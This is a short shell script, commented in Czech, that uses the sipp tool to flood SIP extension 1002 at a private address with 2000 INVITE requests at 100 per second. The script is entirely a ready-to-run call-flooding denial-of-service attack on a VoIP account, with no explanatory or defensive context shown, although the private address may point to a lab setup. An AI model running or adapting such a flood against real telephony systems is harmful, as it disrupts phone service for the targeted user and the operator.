#!/bin/sh
# INVITE flood na ucet 1002
TARGET=10.10.0.10
sipp -sn uac $TARGET:5060 -s 1002 -r 100 -m 2000
